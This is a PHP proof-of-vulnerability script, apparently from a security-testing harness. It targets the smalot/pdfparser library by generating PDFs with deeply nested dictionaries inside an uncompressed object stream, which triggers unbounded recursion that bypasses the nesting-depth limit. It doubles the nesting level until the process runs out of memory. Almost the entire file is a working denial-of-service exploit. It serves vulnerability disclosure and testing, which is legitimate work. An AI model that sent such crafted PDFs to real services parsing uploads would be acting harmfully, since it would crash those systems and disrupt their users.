<?php
declare(strict_types=1);
/* PoV: smalot-pdfparser / objstm_dict — n-deep nested dictionary inside an uncompressed /ObjStm stream -> ElementStruct::parse recursion (maxNestingDepth not applied)
 * Amplifier: n-deep nested dictionary inside an uncompressed /ObjStm stream -> ElementStruct::parse recursion (maxNestingDepth not applied)
 * Expected terminal signal: out-of-memory.
 *   composer install && php instances/02-objstm-dict/pov/main.php
 */
require __DIR__ . '/../../../vendor/autoload.php';

function generate(int $n): string {
    $build_pdf = function (string $inner): string {
    $content = '3 0 ' . $inner;
    $len = strlen($content);

    $head = "%PDF-1.5\n";
    $obj = "1 0 obj\n"
         . "<< /Type /ObjStm /N 1 /First 4 /Length $len >>\n"
         . "stream\n" . $content . "\nendstream\nendobj\n";
    $objOffset = strlen($head);
    $body = $head . $obj;

    $xrefOffset = strlen($body);
    $xref = "xref\n0 2\n"
          . sprintf("%010d %05d f \n", 0, 65535)
          . sprintf("%010d %05d n \n", $objOffset, 0);
    $trailer = "trailer\n<< /Size 2 /Root 2 0 R >>\n";
    $tail = "startxref\n$xrefOffset\n%%EOF";

    return $body . $xref . $trailer . $tail;
};
return $build_pdf(str_repeat('<< /A ', $n) . '1' . str_repeat(' >>', $n));
}

function consume(string $data): void {
    (new \Smalot\PdfParser\Parser())->parseContent($data);
}

/* --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) --- */
function pov_bounded(\Throwable $e): string {
    $lines = explode("\n", $e->getMessage() . "\n" . $e->getTraceAsString());
    if (count($lines) > 40) { $lines = array_slice($lines, 0, 40); }
    return implode("\n", $lines);
}
function pov_escalate(callable $generate, callable $consume): void {
    // 60s watchdog via pcntl if available; a hard fatal (OOM / stack) aborts uncaught.
    if (function_exists('pcntl_async_signals') && function_exists('pcntl_alarm')) {
        pcntl_async_signals(true);
        pcntl_signal(SIGALRM, function () {
            echo "timeout reached\n";
            flush();
            exit(3);
        });
        pcntl_alarm(60);
    }
    $level = 1;
    while (true) {
        echo "input at level {$level} started\n"; flush();
        $t0 = hrtime(true);
        $data = $generate($level);
        $genUs = intdiv(hrtime(true) - $t0, 1000);
        $t1 = hrtime(true);
        try {
            $consume($data);
            $loadUs = intdiv(hrtime(true) - $t1, 1000);
            $bytes = strlen($data);
            echo "input at level {$level} is {$bytes} bytes, generated in {$genUs}ms and consumed in {$loadUs}ms\n";
        } catch (\Throwable $e) {
            // benign per-level domain error (a guard): report and continue
            echo "--- other exception stacktrace started here --- \n";
            echo "at input level {$level} (consumption)\n";
            echo pov_bounded($e) . "\n";
            echo "--- other exception stacktrace ends here --- \n";
        }
        flush();
        $level *= 2;
    }
}

pov_escalate('generate', 'consume');
